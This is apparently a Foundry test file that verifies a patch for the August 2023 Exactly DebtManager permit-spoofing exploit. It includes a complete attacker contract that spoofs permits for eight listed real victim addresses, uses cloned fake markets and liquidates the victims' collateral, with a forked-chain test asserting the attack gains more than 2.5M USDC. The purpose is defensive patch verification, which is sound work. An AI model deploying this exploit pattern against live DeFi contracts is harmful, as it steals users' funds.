// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "./2023-08-Exactly.sol";

// Patch verification for the Exactly (Aug 2023) DebtManager permit-spoofing exploit.
//
// The fix (patch/fix.diff) is Exactly's own hotfix commit e73bfb2 ("debt-manager: validate
// markets"): a new checkMarket() reverts with MarketNotListed() unless the Auditor lists the
// market, and every leverage / deleverage / cross-asset / roll path and both flash callbacks
// call it. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over the DebtManager
// implementation 0x16748c... that the proxy 0x675d...2106 delegatecalls into.
//
// The attack is the PoC's testExploit() (test/2023-08-Exactly.sol) moved into its own contract
// so it can run against both versions; it uses the PoC's FakeMarket unchanged. Only the
// log lines are left out (they are view calls).
//
// The full attack needs ~100M gas, more than the forked block's 30M gas limit, hence
// --disable-block-gas-limit. Run offline:
//   _shared/run_poc.sh 2023-08-Exactly_exp --match-path test/Exactly_patch.sol --disable-block-gas-limit -vv

interface IDebtManagerFull {
    function leverage(address market, uint256 deposit, uint256 ratio) external;
    function approve(address market) external;
}

IERC20 constant USDC_ = IERC20(0x7F5c764cBc14f9669B88837ca1490cCa17c31607);
IexaUSDC constant EXA_USDC = IexaUSDC(0x81C9A7B55A4df39A9B7B5F781ec0e53539694873);
address constant DEBT_MANAGER = 0x675d410dcf6f343219AAe8d1DDE0BFAB46f52106; // proxy
address constant DEBT_MANAGER_IMPL = 0x16748Cb753A68329cA2117a7647aA590317EbF41; // vulnerable logic

/// ContractTest.testExploit() from test/2023-08-Exactly.sol, as a standalone contract.
contract ExactlyAttacker {
    IERC20 USDC = USDC_;
    IexaUSDC exaUSDC = EXA_USDC;
    INonfungiblePositionManager UNIV3NFTManager =
        INonfungiblePositionManager(0xC36442b4a4522E871399CD717aBDD847Ab11FE88);
    IDebtManager DebtManager = IDebtManager(DEBT_MANAGER);
    IQuoter Quoter = IQuoter(0xb27308f9F90D607463bb33eA1BeBb41C27CE5AB6);
    IAuditor Auditor = IAuditor(0xaEb62e6F27BC103702E7BC879AE98bceA56f027E);
    address USDCPirceFeed = 0x16a9FA2FDa030272Ce99B29CF780dFA30361E0f3;
    FakeMarket fakeMarket;
    FakeMarket[] fakeMarketList;
    address[] victimList;
    uint256[] maturityList = [
        1_693_440_000,
        1_693_440_000 + 4 weeks,
        1_693_440_000 + 8 weeks,
        1_693_440_000 + 12 weeks,
        1_693_440_000 + 16 weeks,
        1_693_440_000 + 20 weeks
    ];

    constructor(address[8] memory victims) {
        for (uint256 i; i < 8; ++i) victimList.push(victims[i]);
    }

    function Clone(address target) public returns (address result) {
        bytes20 targetBytes = bytes20(target);
        assembly {
            let clone := mload(0x40)
            mstore(clone, 0x3d602d80600a3d3981f3363d3d373d3d3d363d73000000000000000000000000)
            mstore(add(clone, 0x14), targetBytes)
            mstore(add(clone, 0x28), 0x5af43d82803e903d91602b57fd5bf30000000000000000000000000000000000)
            result := create(0, clone, 0x37)
        }
    }

    function run() external {
        fakeMarket = new FakeMarket();
        for (uint256 i; i < 16; ++i) {
            address miniProxy = Clone(address(fakeMarket));
            fakeMarketList.push(FakeMarket(miniProxy));
            FakeMarket(miniProxy).init(
                address(UNIV3NFTManager),
                address(Auditor),
                address(DebtManager),
                address(exaUSDC),
                address(Quoter),
                address(USDC),
                address(USDCPirceFeed),
                1_000_000
            );
        }

        USDC.approve(address(exaUSDC), type(uint256).max);

        for (uint256 i; i < 8; ++i) {
            fakeMarketList[i].setVictim(victimList[i]);
            DebtManager.leverage(
                address(fakeMarketList[i]),
                0,
                0,
                0,
                IDebtManager.Permit({account: address(victimList[i]), deadline: 0, v: 0, r: bytes32(0), s: bytes32(0)})
            );
        }

        uint256 depositAmount = USDC.balanceOf(address(this)) * 9 / 10;
        uint256 share = exaUSDC.deposit(depositAmount, address(this));

        for (uint256 i; i < 6; ++i) {
            Auditor.accountLiquidity(address(victimList[0]), address(0), 0);
            exaUSDC.borrowAtMaturity(
                maturityList[i], depositAmount / 2, type(uint256).max, address(this), address(this)
            );
            exaUSDC.repayAtMaturity(maturityList[i], type(uint256).max, type(uint256).max, address(this));
        }

        exaUSDC.redeem(share, address(this), address(this));

        for (uint256 i; i < 8; ++i) {
            try exaUSDC.liquidate(victimList[i], type(uint256).max, address(exaUSDC)) {}
            catch {
                continue;
            }
            fakeMarketList[i + 8].setVictim(victimList[i]);
            try DebtManager.leverage(
                address(fakeMarketList[i + 8]),
                0,
                0,
                0,
                IDebtManager.Permit({account: address(victimList[i]), deadline: 0, v: 0, r: bytes32(0), s: bytes32(0)})
            ) {} catch {
                continue;
            }
        }
    }
}

contract ExactlyPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x16748cb753a68329ca2117a7647aa590317ebf41.hex";
    bytes4 constant MARKET_NOT_LISTED = bytes4(keccak256("MarketNotListed()"));

    address[8] victims = [
        0xF35e261393F9705e10B378C6785582B2a5A71094,
        0x87bF260aef0Efd0AB046417ba290f69aE24C1642,
        0x3cf3c6a96357e26DE5c6F8Be745DC453AAD59249,
        0x551Cfb91aCd97572BA1C2B177EEB667c207CE759,
        0x2f0D2701b620B639e44E1824446a0d63D7a05C31,
        0x8789E0a45b270d7fd9aeD1a72682f6530a722c50,
        0xd1aDb83CD6390c6bBd619Fdd79fC37F9f58f1a4C,
        0x055a0495104AeA25551E7A58eBA88DC56709E871
    ];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 108_375_557);
        vm.label(DEBT_MANAGER, "DebtManager");
        vm.label(address(EXA_USDC), "exaUSDC");
        vm.label(address(USDC_), "USDC");
        // anvil_state.json holds the placeholder code 0x00 at the CREATE addresses of this test
        // contract's first nonces (where the recorded run deployed its contracts), so a plain
        // `new` hits CreateCollision there (the PoC's own testExploit() fails that way). Starting
        // from a later nonce deploys the attacker and its fake markets at unused addresses.
        vm.setNonce(address(this), 1_000);
    }

    function _applyPatch() internal {
        vm.etch(DEBT_MANAGER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _victimShares() internal view returns (uint256[8] memory shares, uint256 total) {
        for (uint256 i; i < 8; ++i) {
            shares[i] = EXA_USDC.balanceOf(victims[i]);
            total += shares[i];
        }
    }

    /// Control: on the original DebtManager the attack takes the victims' exaUSDC collateral.
    function test_vulnerable_victimsCollateralSeized() public {
        ExactlyAttacker attacker = new ExactlyAttacker(victims);
        uint256 usdcBefore = USDC_.balanceOf(address(attacker));
        (, uint256 victimsBefore) = _victimShares();

        attacker.run();

        uint256 usdcAfter = USDC_.balanceOf(address(attacker));
        (, uint256 victimsAfter) = _victimShares();
        emit log_named_decimal_uint("vulnerable: attacker USDC before", usdcBefore, 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC after", usdcAfter, 6);
        emit log_named_decimal_uint("vulnerable: victims' exaUSDC shares before", victimsBefore, 6);
        emit log_named_decimal_uint("vulnerable: victims' exaUSDC shares after", victimsAfter, 6);
        assertGt(usdcAfter, usdcBefore + 2_500_000e6, "attacker gains > 2.5M USDC");
        assertLt(victimsAfter, victimsBefore / 2, "victims lose most of their exaUSDC collateral");
    }

    /// The patched DebtManager: the same attack reverts with MarketNotListed() at its first
    /// leverage() call, and no victim position or attacker balance changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ExactlyAttacker attacker = new ExactlyAttacker(victims);
        uint256 usdcBefore = USDC_.balanceOf(address(attacker));
        (uint256[8] memory sharesBefore, uint256 victimsBefore) = _victimShares();

        vm.expectRevert(MARKET_NOT_LISTED);
        attacker.run();

        (uint256[8] memory sharesAfter, uint256 victimsAfter) = _victimShares();
        emit log_named_decimal_uint("patched: attacker USDC", USDC_.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: victims' exaUSDC shares", victimsAfter, 6);
        assertEq(USDC_.balanceOf(address(attacker)), usdcBefore, "attacker USDC unchanged");
        for (uint256 i; i < 8; ++i) {
            assertEq(sharesAfter[i], sharesBefore[i], "victim exaUSDC unchanged");
        }
        assertEq(victimsAfter, victimsBefore);

        // The entry point the attack re-entered from the fake market's deposit()
        // (crossDeleverage) rejects a fake market as well, even when called directly.
        FakeMarket fake = new FakeMarket();
        vm.expectRevert(MARKET_NOT_LISTED);
        IDebtManager(DEBT_MANAGER).crossDeleverage(address(EXA_USDC), address(fake), 500, 0, 0, 0);
    }

    /// The patch keeps DebtManager usable with a real, listed market: an honest user can
    /// approve the market and deposit through leverage() (ratio 1x = plain deposit).
    function test_patched_leverageWithListedMarketStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000e6;
        deal(address(USDC_), alice, amount);

        IDebtManagerFull dm = IDebtManagerFull(DEBT_MANAGER);
        dm.approve(address(EXA_USDC)); // permissionless; passes checkMarket for a listed market

        vm.startPrank(alice);
        USDC_.approve(DEBT_MANAGER, amount);
        dm.leverage(address(EXA_USDC), amount, 1e18);
        vm.stopPrank();

        uint256 shares = EXA_USDC.balanceOf(alice);
        uint256 assets = EXA_USDC.convertToAssets(shares);
        emit log_named_decimal_uint("patched: alice exaUSDC shares", shares, 6);
        emit log_named_decimal_uint("patched: alice exaUSDC in assets", assets, 6);
        assertEq(USDC_.balanceOf(alice), 0, "alice's USDC went in");
        assertGt(shares, 0, "alice received exaUSDC shares");
        assertApproxEqAbs(assets, amount, 1, "shares are worth the deposit");
    }
}
